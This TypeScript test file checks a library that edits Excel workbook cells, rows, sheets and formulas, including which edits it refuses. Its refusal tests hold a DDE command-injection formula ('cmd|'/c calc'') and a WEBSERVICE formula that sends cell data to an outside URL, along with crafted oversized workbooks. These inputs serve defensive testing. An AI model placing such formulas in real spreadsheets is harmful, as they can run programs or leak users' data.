// The cells of a workbook changed in its own parts: what is written, what stays byte for byte, the
// formulas that lose their results, and what is refused.

import type { DocumentEdit } from "@statewalker/system.files/api";
import { notEdited } from "@statewalker/system.files/content";
import { strFromU8, strToU8, unzipSync, zipSync } from "fflate";
import { expect, test } from "vitest";
import { officeDocument } from "../src/content/index.js";
import { editExcel, excelCells } from "../src/excel/edit.js";
import { readFormula, shifted } from "../src/excel/formula.js";
import { makeExcel } from "../src/make/excel.js";
import { namedTable } from "../src/table.js";

const REL = "http://schemas.openxmlformats.org/officeDocument/2006/relationships";
const MAIN = "http://schemas.openxmlformats.org/spreadsheetml/2006/main";
const rel = (id: string, kind: string, target: string) =>
  `<Relationship Id="${id}" Type="${REL}/${kind}" Target="${target}"/>`;

interface Given {
  budget?: string;
  other?: string;
  book?: string;
  more?: Record<string, string>;
  after?: string;
}
/** A budget: rows with prices, their sums by a formula that repeats, a total, and a sheet that
 * takes from it. Styles: 1 a date, 2 a percentage, 3 text. */
function workbook({ budget, other, book = "", more = {}, after = "" }: Given = {}): Uint8Array {
  const parts: Record<string, string> = {
    "[Content_Types].xml": `<Types xmlns="t"><Override PartName="/xl/workbook.xml" ContentType="a"/><Override PartName="/xl/calcChain.xml" ContentType="b"/></Types>`,
    "xl/workbook.xml": `<workbook xmlns="${MAIN}" xmlns:r="${REL}"><sheets><sheet name="Budget" sheetId="1" r:id="rId1"/><sheet name="Year's end" sheetId="4" r:id="rId2"/></sheets>${book}<calcPr calcId="191029"/></workbook>`,
    "xl/_rels/workbook.xml.rels": `<Relationships xmlns="r">${rel("rId1", "worksheet", "worksheets/sheet1.xml")}${rel("rId2", "worksheet", "worksheets/sheet2.xml")}${rel("rId3", "calcChain", "calcChain.xml")}</Relationships>`,
    "xl/calcChain.xml": '<calcChain><c r="D2" i="1"/></calcChain>',
    "xl/sharedStrings.xml": "<sst><si><t>Item</t></si><si><t>Tea &amp; milk</t></si></sst>",
    "xl/styles.xml": `<styleSheet xmlns="${MAIN}"><cellXfs count="4"><xf numFmtId="0"/><xf numFmtId="14"/><xf numFmtId="9"/><xf numFmtId="49"/></cellXfs></styleSheet>`,
    "xl/worksheets/sheet1.xml": `<worksheet xmlns="${MAIN}"><dimension ref="A1:D4"/><sheetData>${
      budget ??
      '<row r="1" spans="1:4"><c r="A1" t="s" s="3"><v>0</v></c><c r="B1" t="inlineStr"><is><t>Price</t></is></c><c r="C1" t="inlineStr"><is><t>Count</t></is></c><c r="D1" t="inlineStr"><is><t>Sum</t></is></c></row><row r="2" spans="1:4" ht="20"><c r="A2" t="s"><v>1</v></c><c r="B2"><v>3</v></c><c r="C2"><v>2</v></c><c r="D2"><f t="shared" ref="D2:D3" si="0">B2*$C2</f><v>6</v></c></row><row r="3" spans="1:4"><c r="A3" t="inlineStr"><is><t>Wood</t></is></c><c r="B3"><v>5</v></c><c r="C3"><v>4</v></c><c r="D3"><f t="shared" si="0"/><v>20</v></c></row><row r="4"><c r="D4" s="2"><f>SUM(D2:D3)</f><v>26</v></c></row>'
    }</sheetData>${after}</worksheet>`,
    "xl/worksheets/sheet2.xml": `<worksheet xmlns="${MAIN}"><sheetData>${
      other ??
      '<row r="2"><c r="B2" s="1"><v>46143</v></c><c r="C2"><f>Budget!D4*2</f><v>52</v></c><c r="D2"><f>B2+1</f><v>46144</v></c></row>'
    }</sheetData></worksheet>`,
    "xl/charts/chart1.xml": "<chart>  kept </chart>",
    ...more,
  };
  return zipSync(Object.fromEntries(Object.entries(parts).map(([k, v]) => [k, strToU8(v)])));
}
const partOf = (bytes: Uint8Array, name: string) => {
  const part = unzipSync(bytes)[name];
  return part && strFromU8(part);
};
const cells = (bytes: Uint8Array, sheet?: string, range?: string) => {
  const read = excelCells(bytes, sheet);
  return read.cells && namedTable(read.cells, range)?.cells;
};
const set = (all: Record<string, string | number | boolean>, sheet?: string): DocumentEdit => ({
  do: "set-cells",
  ...(sheet ? { sheet } : {}),
  cells: Object.entries(all).map(([cell, value]) => ({ cell, value })),
});
const refused = (make: () => unknown) => {
  try {
    make();
  } catch (e) {
    const no = notEdited(e);
    if (!no) throw e;
    return `${no.code} ${no.data.what ?? ""}`.trim();
  }
  return "not refused";
};

test("the cells are read by their names, with their formulas", () => {
  expect(cells(workbook())).toBe(
    [
      "| | A | B | C | D |",
      "| --- | --- | --- | --- | --- |",
      "| 1 | Item | Price | Count | Sum |",
      "| 2 | Tea & milk | 3 | 2 | =B2*$C2 → 6 |",
      "| 3 | Wood | 5 | 4 | =B3*$C3 → 20 |",
      "| 4 |  |  |  | =SUM(D2:D3) → 2600% |",
    ].join("\n"),
  );
  expect(cells(workbook(), "year's END", "B1:B9")).toContain("| 2 | 2026-05-01 |");
  expect(excelCells(workbook(), "None")).toEqual({ sheets: ["Budget", "Year's end"] });
  const many = { rows: Array.from({ length: 700 }, (_, i) => i + 1), filled: () => [0] };
  expect(namedTable({ ...many, text: () => "a|b\nc" }, undefined)?.next).toBe(501);
  expect(namedTable({ ...many, text: () => "x" }, "nothing")).toBeUndefined();
});

test("a cell is set in its place, and all else stays as it is", () => {
  const before = workbook();
  const { bytes, places, stale } = editExcel(before, [set({ b2: 4 })]);
  expect(places).toEqual([{ edit: 1, where: "Budget!B2", before: "3", after: "4" }]);
  // its product, the total, and what the other sheet takes of it; not the other product
  expect(stale).toBe(3);
  const sheet = partOf(bytes, "xl/worksheets/sheet1.xml") as string;
  expect(sheet).toContain('<c r="B2"><v>4</v></c>');
  expect(sheet).toContain('<c r="D2"><f t="shared" ref="D2:D3" si="0">B2*$C2</f></c>');
  expect(sheet).toContain('<c r="D3"><f t="shared" si="0"/><v>20</v></c>');
  expect(sheet).toContain('<c r="D4" s="2"><f>SUM(D2:D3)</f></c>');
  expect(partOf(bytes, "xl/worksheets/sheet2.xml")).toContain(
    '<c r="C2"><f>Budget!D4*2</f></c><c r="D2"><f>B2+1</f><v>46144</v></c>',
  );
  expect(partOf(bytes, "xl/workbook.xml")).toContain(
    '<calcPr calcId="191029" fullCalcOnLoad="1"/>',
  );
  for (const same of ["xl/charts/chart1.xml", "xl/styles.xml", "xl/calcChain.xml"])
    expect(partOf(bytes, same), same).toBe(partOf(before, same));
});

test("each kind of value is written as such, in the look of its cell", () => {
  const { bytes, places } = editExcel(workbook(), [
    set({
      A3: "Wood & <nails>",
      B3: "7.5",
      C3: true,
      F3: "=sum(B2:B3)",
      A4: "'=no formula",
      B4: "007",
    }),
    set({ B2: "2026-05-02", B3: "2026-05-02", B4: "15%", D2: "" }, "Year's end"),
    set({ C2: '=MAXIFS(Budget!B2:B3,Budget!A2:A3,"x,)")', A1: "=A2" }, "Year's end"),
  ]);
  const one = partOf(bytes, "xl/worksheets/sheet1.xml");
  expect(one).toContain('<t xml:space="preserve">Wood &amp; &lt;nails&gt;</t>');
  expect(one).toContain('<c r="B3"><v>7.5</v></c><c r="C3" t="b"><v>1</v></c>');
  expect(one).toContain('<c r="F3"><f>SUM(B2:B3)</f></c></row>');
  expect(one).toContain(
    '<row r="4"><c r="A4" t="inlineStr"><is><t xml:space="preserve">=no formula',
  );
  expect(one).toContain('<t xml:space="preserve">007</t>');
  expect(one).toContain('<dimension ref="A1:F4"/>');
  const two = partOf(bytes, "xl/worksheets/sheet2.xml");
  expect(two).toContain('<sheetData><row r="1"><c r="A1"><f>A2</f></c></row><row r="2">');
  expect(two).toContain('<c r="B2" s="1"><v>46144</v></c>');
  expect(two).toContain("<f>_xlfn.MAXIFS(Budget!B2:B3,Budget!A2:A3,&quot;x,)&quot;)</f>");
  // a date and a share in cells of no format get one
  expect(two).toContain('<row r="3"><c r="B3" s="4"><v>46144</v></c></row>');
  expect(two).toContain('<row r="4"><c r="B4" s="5"><v>0.15</v></c></row>');
  expect(partOf(bytes, "xl/styles.xml")).toContain(
    '<cellXfs count="6"><xf numFmtId="0"/><xf numFmtId="14"/><xf numFmtId="9"/><xf numFmtId="49"/><xf numFmtId="14" applyNumberFormat="1"/><xf numFmtId="9" applyNumberFormat="1"/>',
  );
  expect(places.map(({ where, after }) => `${where} ${after}`)).toContain(
    "Year's end!B2 2026-05-02",
  );
  // a formula went: the order they were worked out in goes too
  expect(partOf(bytes, "xl/calcChain.xml")).toBeUndefined();
  expect(partOf(bytes, "[Content_Types].xml")).not.toContain("calcChain");
  expect(partOf(bytes, "xl/_rels/workbook.xml.rels")).not.toContain("calcChain");
});

test("a formula others repeat is written out for them when it goes", () => {
  const { bytes } = editExcel(workbook(), [set({ D2: 1 })]);
  const sheet = partOf(bytes, "xl/worksheets/sheet1.xml");
  expect(sheet).toContain('<c r="D3"><f>B3*$C3</f><v>20</v></c>');
  expect(cells(bytes, undefined, "D2:D4")).toContain("| 4 | =SUM(D2:D3) |");
});

test("rows go under the last one in its look, and into its table", () => {
  const table = (ref: string) =>
    `<table xmlns="${MAIN}" id="1" name="T" displayName="T" ref="${ref}"><autoFilter ref="${ref}"/><tableColumns count="2"/></table>`;
  const given = workbook({
    budget:
      '<row r="1"><c r="B1" t="s"><v>0</v></c><c r="C1" t="inlineStr"><is><t>When</t></is></c></row><row r="2"><c r="B2" s="3" t="s"><v>1</v></c><c r="C2" s="1"><v>46143</v></c></row>',
    other: '<row r="1"><c r="A1"><f>COUNTA(T[Item])</f><v>1</v></c></row>',
    more: {
      "xl/worksheets/_rels/sheet1.xml.rels": `<Relationships>${rel("rId1", "table", "../tables/table1.xml")}</Relationships>`,
      "xl/tables/table1.xml": table("B1:C2"),
    },
  });
  const { bytes, places, stale } = editExcel(given, [
    {
      do: "add-rows",
      rows: [
        ["Oil", "2026-06-01"],
        ["Salt", ""],
      ],
    },
    { do: "add-rows", rows: [["Rice"]] },
  ]);
  expect(places).toEqual([
    { edit: 1, where: "Budget, rows 3–4", after: "Oil | 2026-06-01\nSalt | " },
    { edit: 2, where: "Budget, row 5", after: "Rice" },
  ]);
  const sheet = partOf(bytes, "xl/worksheets/sheet1.xml");
  expect(sheet).toContain('<c r="C3" s="1"><v>46174</v></c></row><row r="4">');
  expect(sheet).toContain('<c r="C4" s="1"/>');
  expect(partOf(bytes, "xl/tables/table1.xml")).toBe(table("B1:C5"));
  expect(stale).toBe(1);
  expect(refused(() => editExcel(given, [set({ B1: "Name" })]))).toContain("the name of a column");
  // the same name is no change
  expect(editExcel(given, [set({ B1: "Item" })]).places).toEqual([]);
  // a sheet that ends with its total says how to go on
  const totals = refused(() => editExcel(workbook(), [{ do: "add-rows", rows: [["Oil"]] }]));
  expect(totals).toContain("ends with its totals (row 4)");
});

test("a sheet is added with its rows, and later changes find it", () => {
  const { bytes, stale } = editExcel(workbook(), [
    {
      do: "add-sheet",
      sheet: "Notes & more",
      rows: [
        ["Day", "Sum"],
        ["2026-01-31", "=Budget!D4"],
      ],
    },
    set({ C2: "seen" }, "notes & MORE"),
  ]);
  expect(partOf(bytes, "xl/workbook.xml")).toContain('name="Notes &amp; more" sheetId="5"');
  expect(cells(bytes, "Notes & more")).toContain("| 2 | 2026-01-31 | =Budget!D4 | seen |");
  expect(stale).toBe(1);
  expect(officeDocument("a.xlsx", bytes).sections.map((s) => s.title)).toContain("Notes & more");
  for (const name of ["budget", "a/b", " x"])
    expect(refused(() => editExcel(workbook(), [{ do: "add-sheet", sheet: name }]))).toMatch(
      /^cannot-change/,
    );
});

test("a workbook made here is changed here", () => {
  const { bytes } = makeExcel("| Name | Euros |\n| --- | --- |\n| Tea | 3.50 |\n");
  const next = editExcel(bytes, [{ do: "add-rows", rows: [["Milk", 1.2]] }]).bytes;
  expect(cells(next)).toContain("| 3 | Milk | 1.2 |");
});

test("cells and rows that do not say where they are keep their places", () => {
  const given = workbook({
    budget:
      '<row><c><v>1</v></c><c><v>2</v></c></row><row><c r="C2"><v>3</v></c><c><v>4</v></c></row>',
  });
  const { bytes } = editExcel(given, [set({ A2: 9, C1: 8 })]);
  expect(cells(bytes)).toContain("| 1 | 1 | 2 | 8 |  |\n| 2 | 9 |  | 3 | 4 |");
});

test("elements with a prefix are written with it", () => {
  const given = workbook({
    more: {
      "xl/worksheets/sheet1.xml": `<x:worksheet xmlns:x="${MAIN}"><x:sheetData/></x:worksheet>`,
    },
  });
  expect(partOf(editExcel(given, [set({ B2: "a" })]).bytes, "xl/worksheets/sheet1.xml")).toContain(
    '<x:sheetData><x:row r="2"><x:c r="B2" t="inlineStr"><x:is><x:t xml:space="preserve">a</x:t></x:is></x:c></x:row></x:sheetData>',
  );
});

test("a formula that names no cells by itself, a name, and an array lose their results too", () => {
  const given = workbook({
    book: '<definedNames><definedName name="Prices">Budget!$B$2:$B$3</definedName><definedName name="Far">Budget!$Z$9</definedName></definedNames>',
    other:
      '<row r="1"><c r="A1"><f>SUM(Prices)</f><v>8</v></c><c r="B1"><f>Far</f><v>0</v></c><c r="C1"><f>INDIRECT("Budget!B"&amp;2)</f><v>3</v></c></row><row r="2"><c r="A2"><f t="array" ref="A2:B2">Budget!B2:C2</f><v>3</v></c><c r="B2"><v>2</v></c></row>',
  });
  const { bytes, stale } = editExcel(given, [set({ B2: 4 })]);
  const sheet = partOf(bytes, "xl/worksheets/sheet2.xml");
  expect(sheet).toContain('<c r="A1"><f>SUM(Prices)</f></c><c r="B1"><f>Far</f><v>0</v></c>');
  expect(sheet).toContain('<c r="C1"><f>INDIRECT("Budget!B"&amp;2)</f></c>');
  expect(sheet).toContain('Budget!B2:C2</f></c><c r="B2"></c>');
  // the product, the total, and three here
  expect(stale).toBe(5);
  expect(refused(() => editExcel(given, [set({ B2: 1 }, "Year's end")]))).toContain("A2:B2");
});

test("what cannot be changed is refused, with the reason", () => {
  const no = (edit: DocumentEdit, given: Given = {}) =>
    refused(() => editExcel(workbook(given), [edit]));
  expect(no(set({ B2: 1 }, "None"))).toBe("no-sheet");
  expect(no(set({ XFE1: 1 }))).toBe("no-cell");
  expect(no(set({ B2: 1 }), { after: '<mergeCells><mergeCell ref="A2:B2"/></mergeCells>' })).toBe(
    "no-cell",
  );
  expect(no(set({ B2: 1 }), { after: '<sheetProtection sheet="1"/>' })).toContain("protected");
  expect(no({ do: "replace", old: "Tea", new: "Oil" })).toContain("`set-cells`");
  for (const [formula, why] of [
    ["=SUM(B2:B3", "does not close"],
    ["=SUM(B2;B3)", "commas"],
    ["=B2+", "ends too early"],
    ["=B2 3", "out of place"],
    ["=)", "a bracket"],
    ["=Nowhere!B2", 'no sheet "Nowhere"'],
    ["=SUM(T[Item])", 'no table "T"'],
    ["=FILTER(A2:A3,B2:B3>3)", "FILTER"],
    ['=WEBSERVICE("https://a.b?"&B2)', "outside of the file"],
    ["=cmd|'/c calc'!A0", "out of place"],
    ["=[1]Sheet1!A1", "out of place"],
    ["=T[@P]*2", "[#This Row]"],
    ["={SUM(A1:A2)}", "only constants"],
    ['="Total " A2', "out of place"],
    ["=5 A2", "out of place"],
    ["=SUMIFS()", "SUMIFS takes other arguments"],
    ["=IF()", "IF takes other arguments"],
    ["=ROUND(A2)", "ROUND takes other arguments"],
    [`="${"a".repeat(256)}"`, "255 letters"],
  ] as const)
    expect(no(set({ B2: formula })), formula).toContain(why);
});

test("formulas are read as Excel writes them", () => {
  for (const good of [
    '-(A1+$B$2%)*2^3&"a""b"',
    "IF(A1<>B1,,TRUE)",
    "'It''s'!A1:B2",
    "SUM(A:A,2:4,Sheet_1!C$1)",
    "SUM((A1,B2))",
    "A1:B3 B2:C4",
    'VLOOKUP(A1,{1,"a}";2,"b"},2,FALSE)',
    "T[[#Headers],[a']b]]",
    "1.5E+3+.5",
    "TODAY()+ROUND(A1,2)+IF(A1,,)+MyRate()",
    "{1,-2.5;TRUE,#N/A}",
    "A:A 2:2",
    "LOG10(TAX)",
    "#REF!+#N/A",
  ])
    expect(readFormula(good).wrong, good).toBeUndefined();
  expect(readFormula("'It''s'!A1:B2+LOG10(C3)").cells).toMatchObject([
    { sheet: "It's", area: { row: 1, column: 0, lastRow: 2, lastColumn: 1 } },
    { area: { row: 3, column: 2 } },
  ]);
  expect(shifted('A1+$A1+A$1+$A$1+"A1"+S!B2:C3+D:D+5:5', 2, 1)).toBe(
    'B3+$A3+B$1+$A$1+"A1"+S!C4:D5+E:E+7:7',
  );
  expect(shifted("A1", -1, 0)).toBe("#REF!");
});

test("a file made to harm its reader is refused, or read in time", () => {
  const start = performance.now();
  expect(readFormula(`{${'"'.repeat(5000)}`).wrong).toBeDefined();
  expect(readFormula(`{${'"'.repeat(5001)}}`).wrong).toBeDefined();
  const damaged = (budget: string) =>
    expect(() => editExcel(workbook({ budget }), [set({ A1: 1 })])).toThrow("damaged");
  damaged('<row r="9999999"><c><v>1</v></c></row>');
  damaged(`<row r="1">${"<c/>".repeat(16_400)}</row>`);
  damaged('<row r="1"><c r="XFE1"/></row>');
  const long = `<row r="1"><c r="A1"><f t="shared" ref="A1:A2" si="0">${"A1+".repeat(20_000)}1</f></c></row><row r="2"><c r="A2"><f t="shared" si="0"/></c></row>`;
  expect(() => cells(workbook({ budget: long }))).toThrow("damaged");
  const types = `<Types>${'<Override x="y"'.repeat(1)}${' PartName="/a"'.repeat(40_000)}`;
  editExcel(workbook({ more: { "[Content_Types].xml": `${types}<a/></Types>` } }), [
    set({ D4: 1 }),
  ]);
  expect(performance.now() - start).toBeLessThan(5000);
});

test("a cell whose attributes are in single quotes is not taken for another", () => {
  const budget = "<row r='1'><c r='C1'><v>3</v></c></row>";
  expect(() => editExcel(workbook({ budget }), [set({ B1: 2 })])).toThrow("damaged");
  for (const other of ['<row r="1"><c r= "C1"><v>3</v></c></row>'])
    expect(() => editExcel(workbook({ budget: other }), [set({ B1: 2 })])).toThrow("damaged");
  for (const after of [
    "<sheetProtection sheet='1'/>",
    "<mergeCells><mergeCell ref='A2:B2'/></mergeCells>",
  ])
    expect(() => editExcel(workbook({ after }), [set({ B2: 2 })])).toThrow("damaged");
  // words that look like one, elsewhere in the sheet, stay as they are
  const after = `<dataValidations><dataValidation prompt="Set status = 'open' -> go" sqref="A1"/></dataValidations>`;
  expect(
    partOf(editExcel(workbook({ after }), [set({ B2: 2 })]).bytes, "xl/worksheets/sheet1.xml"),
  ).toContain(after);
});

test("a repeated formula with a function of its own moves, one that is not read is refused", () => {
  const shared = (text: string) =>
    workbook({
      budget: `<row r="1"><c r="A1"><f t="shared" ref="A1:A2" si="0">${text}</f></c></row><row r="2"><c r="A2"><f t="shared" si="0"/><v>1</v></c></row>`,
    });
  const { bytes } = editExcel(shared("MyRate()*B1"), [set({ A1: 5 })]);
  expect(partOf(bytes, "xl/worksheets/sheet1.xml")).toContain("<f>MyRate()*B2</f>");
  expect(refused(() => editExcel(shared("[1]One!A1+B1"), [set({ A1: 5 })]))).toContain(
    "others repeat",
  );
  expect(cells(shared("[1]One!A1+B1"))).toContain("| 2 | =… → 1 |");
});

test("a range stretched by SUMIF counts, and formulas are always worked out again", () => {
  const given = workbook({
    budget:
      '<row r="1"><c r="A1"><v>1</v></c><c r="B1"><v>10</v></c><c r="C1"><f>SUMIF(A1:A2,1,B1)</f><v>30</v></c></row><row r="2"><c r="A2"><v>1</v></c><c r="B2"><v>20</v></c></row>',
  });
  const { bytes, stale } = editExcel(given, [set({ B2: 500 })]);
  expect(stale).toBe(1);
  expect(partOf(bytes, "xl/worksheets/sheet1.xml")).not.toContain("<v>30</v>");
  const other = editExcel(workbook(), [set({ Z99: 1 })]);
  expect(other.stale).toBeUndefined();
  expect(partOf(other.bytes, "xl/workbook.xml")).toContain("fullCalcOnLoad");
});

test("added rows look as the row above, also where columns have a look, on long sheets too", () => {
  const rows = Array.from(
    { length: 130_000 },
    (_, i) => `<row r="${i + 1}"><c r="A${i + 1}" s="2"><v>1</v></c></row>`,
  );
  const given = workbook({ budget: rows.join("") });
  const parts = unzipSync(given);
  const sheet = strFromU8(parts["xl/worksheets/sheet1.xml"] as Uint8Array);
  parts["xl/worksheets/sheet1.xml"] = strToU8(
    sheet.replace("<sheetData>", '<cols><col min="1" max="1" style="0"/></cols><sheetData>'),
  );
  const { bytes } = editExcel(zipSync(parts), [{ do: "add-rows", rows: [[0.5]] }]);
  expect(partOf(bytes, "xl/worksheets/sheet1.xml")).toContain(
    '<c r="A130001" s="2"><v>0.5</v></c>',
  );
}, 30_000);

test("only the sign before = is a sign", () => {
  const { bytes } = editExcel(workbook(), [set({ F1: "'90s music", G1: "'=x" })]);
  expect(cells(bytes, undefined, "F1:G1")).toContain("| '90s music | =x |");
});
